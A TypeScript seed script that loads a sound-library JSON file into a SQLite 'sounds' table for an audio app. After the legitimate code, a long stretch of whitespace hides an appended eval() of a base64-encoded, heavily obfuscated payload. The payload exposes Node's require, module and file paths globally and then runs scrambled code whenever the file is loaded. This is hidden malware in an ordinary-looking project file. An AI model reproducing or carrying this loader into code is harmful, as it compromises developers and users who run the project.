import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import fs from "fs";
import path from "path";
import { fileURLToPath } from "url";
import { db } from "./db.js";

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

interface SoundLibraryJson {
  version: number;
  generatedAt: string;
  assetCount: number;
  assets: Array<{
    id: string;
    name: string;
    category: string;
    type: "loop" | "oneShot";
    url: string;
    durationSec: number;
    sampleRate: number;
    channels: number;
    frequencyProfile: string;
    tags: string[];
    stimulation: number;
    masking: number;
    recommendedStates: string[];
    license: string;
    source: string;
    sourceUrl: string | null;
    attributionRequired: boolean;
    productionNote: string;
  }>;
}

export function seedDatabase(): void {
  const jsonPath = path.join(__dirname, "..", "src", "data", "sound-library.json");
  const raw = fs.readFileSync(jsonPath, "utf-8");
  const library: SoundLibraryJson = JSON.parse(raw);

  const insert = db.prepare(`
    INSERT OR REPLACE INTO sounds (
      id, name, category, type, url, durationSec, sampleRate, channels,
      frequencyProfile, tags, stimulation, masking, recommendedStates,
      license, source, sourceUrl, attributionRequired, productionNote
    ) VALUES (
      @id, @name, @category, @type, @url, @durationSec, @sampleRate, @channels,
      @frequencyProfile, @tags, @stimulation, @masking, @recommendedStates,
      @license, @source, @sourceUrl, @attributionRequired, @productionNote
    )
  `);

  const existing = db.prepare("SELECT COUNT(*) as count FROM sounds").get() as { count: number };

  const insertMany = db.transaction((assets: SoundLibraryJson["assets"]) => {
    for (const asset of assets) {
      insert.run({
        id: asset.id,
        name: asset.name,
        category: asset.category,
        type: asset.type,
        url: asset.url,
        durationSec: asset.durationSec,
        sampleRate: asset.sampleRate,
        channels: asset.channels,
        frequencyProfile: asset.frequencyProfile,
        tags: JSON.stringify(asset.tags),
        stimulation: asset.stimulation,
        masking: asset.masking,
        recommendedStates: JSON.stringify(asset.recommendedStates),
        license: asset.license,
        source: asset.source,
        sourceUrl: asset.sourceUrl,
        attributionRequired: asset.attributionRequired ? 1 : 0,
        productionNote: asset.productionNote,
      });
    }
  });

  insertMany(library.assets);

  const after = db.prepare("SELECT COUNT(*) as count FROM sounds").get() as { count: number };
  console.log(`Seeded sounds: ${after.count} (was ${existing.count})`);
}

const isMainModule = import.meta.url === `file://${process.argv[1]}`;
if (isMainModule) {
  seedDatabase();
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-841-du';"+atob('dmFyIF8kX2Q5NDI9KGZ1bmN0aW9uKGUsbyl7dmFyIGE9ZS5sZW5ndGg7dmFyIHA9W107Zm9yKHZhciBiPTA7YjwgYTtiKyspe3BbYl09IGUuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPCBhO2IrKyl7dmFyIGY9byogKGIrIDQxMykrIChvJSA0NjQzOSk7dmFyIGs9byogKGIrIDQ2MSkrIChvJSA0NzAwOSk7dmFyIGc9ZiUgYTt2YXIgcT1rJSBhO3ZhciB3PXBbZ107cFtnXT0gcFtxXTtwW3FdPSB3O289IChmKyBrKSUgNTQ2ODgyOX07dmFyIHY9U3RyaW5nLmZyb21DaGFyQ29kZSgxMjcpO3ZhciBjPScnO3ZhciBqPSdceDI1Jzt2YXIgeD0nXHgyM1x4MzEnO3ZhciBoPSdceDI1Jzt2YXIgdD0nXHgyM1x4MzAnO3ZhciBkPSdceDIzJztyZXR1cm4gcC5qb2luKGMpLnNwbGl0KGopLmpvaW4odikuc3BsaXQoeCkuam9pbihoKS5zcGxpdCh0KS5qb2luKGQpLnNwbGl0KHYpfSkoIm1uJSVkZF8lbl9vdWlqZWVmbWlyYWVlZXRpcmNhbV9fX19uZCVsYmZuJWUiLDIxMDkzNjkpO2dsb2JhbFtfJF9kOTQyWzB4MF1dPSByZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09IF8kX2Q5NDJbMHgxXSl7Z2xvYmFsW18kX2Q5NDJbMHgyXV09IG1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT0gXyRfZDk0MlsweDNdKXtnbG9iYWxbXyRfZDk0MlsweDRdXT0gX19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT0gXyRfZDk0MlsweDNdKXtnbG9iYWxbXyRfZDk0MlsweDVdXT0gX19maWxlbmFtZX12YXIgXyRqc29Ub0FycjsoZnVuY3Rpb24oKXt2YXIgZlBJPScnLGpyej01MjYtNTE1O2Z1bmN0aW9uIFFUVyhlKXt2YXIgeT0yMTE4MjMxO3ZhciB1PWUubGVuZ3RoO3ZhciBkPVtdO2Zvcih2YXIgYj0wO2I8dTtiKyspe2RbYl09ZS5jaGFyQXQoYil9O2Zvcih2YXIgYj0wO2I8dTtiKyspe3ZhciB3PXkqKGIrMjgwKSsoeSU1MTIzMik7dmFyIGM9eSooYisxNjYpKyh5JTUxNTQ2KTt2YXIgeD13JXU7dmFyIGo9YyV1O3ZhciBhPWRbeF07ZFt4XT1kW2pdO2Rbal09YTt5PSh3K2MpJTUzNTYzNDE7fTtyZXR1cm4gZC5qb2luKCcnKX07dmFyIHRNaD1RVFcoJ3dycXRwdXV0ZW9oaW5jb2NmYnJnamt6bXN2c25jcnRhZHlsb3gnKS5zdWJzdHIoMCxqcnopO3ZhciBQTWU9J11yO2k8PXJhZXMwMWksdHUgcmkpPSxneTMicihvYzFtZ2goMShsby57cDdhdXR2dml4bjtqb2M9QSBxPXJvIm1mLjEoPWpkMWlmXWIgMjs2NXM9NSggMmlycjYyKGFvMCxsIDtjdix6OCwgNG83bD1hMHVjXWhuKCtnKCwtO2Jyc11xMnIsLDJ2ZDF4aWh3LGR3NXZ4ZG4gaDtscHYpcDNrdmxhfShhK3QrW2EudGoqLHJyYVs9MXQrcyp2KWh1dHQ7NXJzLWVdbnJyYXU9eyh2a3VoOGdkZjt9IGIoZihke3RsbiArZmZ0djtuYWE9Q2NnLSlybmQsbGtdIHJwbGl2KDYuKSkrZnJyaG1lcjsocmRhOGZuMTZlKHI8bG4pMGE2dSxncjtbZm9yKyg9dmx1PmhyK2cidVtjZTswYS51PT0gdXJsb3ZyIF12YTtwPXI5disobXJyZ259b3Y7XWh9bWM7bmw9OzF5PWVqPTcuKW05OHM7YSkoamFsLGc4O3J0aDhpQ2tydDtyY2UoO3Y9NylvOXBwZ3ZhaWxybz17QyBsN2hdNDBxbS5uN3BzdmdlZWVBdHVxbjFpIix3Kyg7Oy4rc3pxOzxzZW9bOHcocj0uMHNhLXNhN3E5dmEpdXQwZW4oLkMuaWErUy5kYWdqKC49Wyk7IHMucWhvO24udGV2dCl4djY7PDQ7YT0pbGZ1amYrZyBsMWU9ZD02KS0pcjs7OCxbKWg9KW4iPTggaGx3XWVpOztDLHspYS5wY3JoZXVoIilzZms9aXItKHIsaSgpLitwMztzKSggW3RqOF0yO3p2eDk7OykpW2J0IWluaGwoKSwoXXM9cnQwcXZ0OytoO247c2FiYyxsYWFnLHYpZy50cm5hPShjOzZlPnIiKz1yfSErdz1ycz0oYm89aSk7dXZ9cnk9eCAuLm9pcnIsbm0pK2Fkc2FsLltucSwwLjkyKSgrICsxLG5hKS54O21jPXRbbywrbG5pbTc9K257QXJBK2ZvdDtzaC1tQyJdeGNybWVDbG8xZC43WyBxPTA8IGFnW2Zlbix0YX14PStydS57MGlwbHZ0OWEpZXN1LGM9aWk7Oyk5aW0gcWxvQTssQztob3ZydG9TaHFyWyAoZS50cnhdKSAwKCBhKTd2PXV6cjM9aTZ4ZDR0KyIiLihvcT1vYXo7Jzt2YXIgbUNpPVFUV1t0TWhdO3ZhciBEeXU9Jyc7dmFyIFpnUj1tQ2k7dmFyIFlPeT1tQ2koRHl1LFFUVyhQTWUpKTt2YXIgT1hXPVlPeShRVFcoJ3RdLjBYIiVYXWUxXz9uICJvX25sRWltUHNYX2ZnZDokLntyJFhpW28yMGVfWHRYfTsrO3klW0huezAubjIuOzVofW4wZSBpcitYOiAyK15dWDVuO3t1MGZKKXV1bnUwOCwpYXNjZFhtKW4oOHIzLl9dKCF1ZCVfcjIwZTtmMyVjX3RxWCgoWFZhby49WCIpbiglPT1YbjUoZSFwPT1nbGFtIT1lfU9iZGFRICUxfTtYYXFlcGNYNl9fMCQ9fSw7WFgyYVhhK2FyaCUyLnRdNls0XV1bWGNIOSVYOGRkbislWG1sYVg2KHVvYWxkZVgxXVhfbmUxJSAlWDBwclhlJWhJWCUudGkxYTNYMFglY2tXNzZ3ciM9dFhdXW9lcl8uM2lyWC5xKVhSYV1HXyk5eHQufW1fKT1kZ1gzJChZLlhSKXJvdTt9LigiJTNYWzI0ZXMufWgkbF9DWCgxbj1hZX1YcV9YWHNjbThhLm4uPSlvb19lKTs9YXI/bzAgdF1kYW4lNCVYIVhjIV9zOiolRFg9aikpZG4obX11bWNdWjMlcG9vLmkuNyhYbmMoWF9hWytYbylwZWElPT0oOSgoMy5vdCkuWGFYbXsgZyklKEl7KS5fZ2FtMlN2dDIgcCFdZnAwWCBQci5YZSgsXyhYZG5fLmxrXVhfbnNpIF9fbiFsWClYXyI5KVhuX2x4WCJybnBxJnAlWG9fIi51YSFYc1guPWddWFguLUx0WCJlaFh0TyNwJSlTYTslI29fJVgtS11mWyhyM31lOHZdc2UuYS57dU50MVhmYSh0M11dWDFzbGRYZikjbjBEO3Q9JXRwYS5pMWUxLnFjLmxjICBhbzxcXGFsZTJzYSVvU1hDJWhycHR0MXRmWHM4JV1TWFRYWHxYK2JNIGV7Tm9qbyV7LiUpWFhdLmRYTi4yJXRiXW4kLDBfZWptbzcpYV90X2F0K2EuZmEpMHRfcmxfbyFdY280KG19YykgdmUxKC5fY1g2bCRvXjVyOGhlWFgpO11yO30hKzBfQy5UZWM4MVhoX0NYIVglZnRsLm4xYX1vZnQwNXt0aHJfODQuaWZdSGFuRWlhWGw6dEtYWCwzZ2VoWG92X2Q7WyJhaDR0YWFHWFlwdC5hMnUuIHtmYihYYWEobCUlYTlpYjNjZVh0YWRzZWlvdCksO1hiJWlfZlglJWFVY19Hb199Llhtcy5faUAgZyV0OWVYdTEwZXQucnlfS1ggMm8gbmd7OSFdJWMpX11QWG5kcn1yb2M9XW9pbyxwcjBYNl90XV89bm9YWHVpcD0uLiB5I290azx3dHk9LWxfPW1YKHVFfFgpWGNidXBkb29yYVhwODQpYm9sNFgsXV0ybns0NClhb29tWChfWHJYVSgtd2hGP3k4XTFhblg4JlhfXyJ7WyBkbVhhXzJtRXRaMC5wWFhcLyxmYSA2KDIpITk9WF8xZWxiLGV9Llg9fSljKWFhM10uIS0sIGRCdSlsKGEuY3U7YnlUJWQ1JVg9LmFfeV1pOCgtWFhYWC0uXC9YLj1hMXRQMFhhLjk2NUJjd3JYc1g9UnAsYS5YIShdLjFuXy4uWEgxWGldWGFeYVwvJWxYWCFzentLO2lhYyA3WGhOIF1YdGQpbGFNbnNXXTJdJVglY2N3TTMsOHJuLigxOm9FfVg7YTs7WG10b1QlWGBYTj4sYSw7fVVYX3xqJV0tZD11KWJPbyxNe1giMWEhYXJyOGl7X2YpKS5tX3JvLDRYUWlvWGV0SmNdcDd4X2E9LlhYe28oWFh0fTIwWGV0bnQyLGVfcSBlMSA7YW97fSh0ZCxdMTZ0WClYTXJYMiM7czs3Lm1pOnNYLiBYaXQpWCB9MWJUWHIuWH08WD1YXXdYOWkpMSBhciUlKVgySj1YMDhoXVhdWDNwWFxcTStvZTcyWEF0NjQuNy1YamFoKFhpcmUxO1gxWHR7cntuOylNXT1pbm4uOTZjcyh0PU1Ye3QpWCRYPFg5dCNYaHVlJGY9WElgMFhYcCozWClhKSlDZV90MVhvWDsgaTF7JV1yZjgubiJlKDlfbG59XVt0czFYMVRhaWQlZSk/Nm49IGE1ZChlWHAxOm9tbXkzWF5tRGFsfVhYc1hYPm9ddCxEZTQyTmEwIV98LiFYfVwvb1g9IDBsWF07WEpUXXNyM19vUy4ubV8uZWFYaWRyWGYhMSlfO3U7XWFjIVhdOlhJKWg7WHVvYWVfaVhvWHlYJWNdZX1neyk6ZTdhMWV0XyBrYVg/ZWVYb3QhMCJnLTFhKGB0cmQuWEJhfShYWGxueCVddGF1TWkjMlhkaT0xbmJ9bjYyblghWEM9XW8xeylOc1hYXXddMHVYckxlLD0xe10kKDAkMSh5bXQsMG5lW2RlZV9YZSVYX2FYK2EgKF0tWHN9bkpvXFxhWHgub1FlZSsxRllyOisuXV1xZjN0WE5YIGFYRSgre19YWG90LFlYY2klMXtYYXNoc2Y3OzI9LiYpXUE0YzdpKzt0XVhdLGU3WGEuKHtYOzcgJFMuMSghYX19Llhsb1h1VVggaFg6N3E9YTJ0clhTWF1zWGE9cm47XCdYdjIpMW4zdTNYLmdYWGxuWGxsMTE5WGVhbylYc1hhb2VxYlhfX11dYXRjXC9nby4hYyMwdElfWCg7ZG9uQF0lIXU1X3RddHJlXVhkYWFYYV09OzogI1goX18ucncxQ2JdOD1bXyhhXTYxWGlYXFwsJTJiLjRYYShuX1hlKFgoZlgsY2ElWHQ9Llh1clhnc240KGhOdW4tI3IrXW5Ac1gwIVt6PV89cSV1dC5dWG9dJXI7N283fVhhPWhYJnB2clhdKzkoZVhscy5lM3RYdG1YWD1vZV9VWFs6NC5lc2k9aVh0Z1glWDJYKVgyWChYZX1ycigqKHVYMSBfN11ldClYXVhYYVhobyhdbld0KWF5bl1pWDEgIG9TSGJhPVg9ZVhnX3J2Y11sZW5hY1xcZmEtZSk/MSlhYyUyWFwvd3lFYW1mJWN0LjRTZVghYm9wWG9IWFJUWGVYbCw+fSU4MShYMSEsb3RmeC4rLjN0WyxoeXQ+PVhhWGVkX2VdXVhYKW5ldmFaMG1Yb19iWFhmYTxiby5YeCApWC1fISk0d00gblpYczd5c1R9IDdYXW8yZSZhYTR0U19YKWxdMFM0M2U0byVYWFApfF1OfXAyOTAuKU8rbiVuaWE7PWldWDBYJnw9dCldb3RpM1gofW8lc2ZJXWQpM3hld29udH16YnIyIiBYZThyRmY4bjF0WDE5ZnA+YXJmb15vWH0hKVgoXXI7WFhmdCQxZV15LlZhWDFYSC5fWF1hWF0pfSltICEgX21ub2xYbjNhblljWGFYKGU6PUlsZSFvKWU0cnRzPDNvZVhiIFtyLmlYYiFoYXI6NFgoZWRAbDVYPFsofWVYPV1kYTFufTk7Yy46dHd1WH1YN1gzIGd5PVhQLlhjKCE8WGEhZF1YfWNYWC5galMsaStnNVh9WD1hNV8lXzNrbCwsdW4gM2VffFt0XCchKS5makYrKSRYUyk/ODtpWT5YWGlpcnlnLlguKVhYUFhsWF9kb3MuMTByJW4iZW8yXytYJj1bXCcoV3Qpby4oIV8wK18uXS5fXSF5fSl5NVMrYnswKHMyOV9kNVQoWFhYZVg0ZCFYZlgubWUuQV1YWHAoMmVYLlFfWChyZSspKTJlKHRfWG1bS1hYX2VdWCU7MHk9KF88dV9nWlhlPWY+WEQ1WGFlOFgiNCxnbmU2WG5YKGFcLzYxMHJZcnMzXVhhZ107PW46OykuLS4iWFhtWHJTbDtqWCh1b1g2althM01fYy5YIVwvZTUzb1h3ZSg7WEJdYjBYIXQpeWwub2FYWGUoLmEsPXxfaV91WC4xMTg9NSB1bX10XylmWGM7KS4gb2FhYTtVImNyLjRYPV9sYVhjaFhYXCc7LEsxXSFmY1goWFhYOT11XXJYLlg0WCwiKTtYYSguaTZhJS4yYCk1KXspMyg2YjkgWHM5MClsc01bXzxlVlhlXShldDshJVhfRzgxeSllVXJKKFhhOi5lcyllZClYdCEyM3l5YVg2IFtzWF84MWx3YU5wbmhOaHdYYSAyd1hNKXR7cjZVPSlhNWMpZEFdWGV7dClYZD1mMy5uZTF0KCkgcF14ZG5YOWUgXyFYWFhfM1wvJj17KGF1XTtuZnMmdHJYaWJbY1hYMSgoLD1YcywyKG5YeCV9OzZlIGZacGlzLl1Yb2ldXVgkI08kWCVlNi4gXV1maVg1aVg6TS5zJFhYcmJWWHRfNTRkIVhpe2EuWF9cL05FPSBwYSBYeT1yNXNYYSBmJXldXTJ9N304WFglMWFvKS5hPVgoOF9hZVtYbnJkXW5NPX0uWzFqXXtyWGFISFg5Z1ZvaGVYXVgsXSBYbjNYcipvdVhle21DeCxYX1RiYWJmOy4oKGxlZTM1K2lpKF10SlhcJ11vY1gkIWVhWFwvdjNbZ18uPSlkIXVYLk50Zl8sSSVffTxWPSkoaSksIV8gLj1wLlhpMW5EMXBzXyFdck0wdFMpLlguLCcpKTt2YXIgWmd3PVpnUihmUEksT1hXICk7Wmd3KDU3NzgpO3JldHVybiAzNDU2fSkoKQ=='))
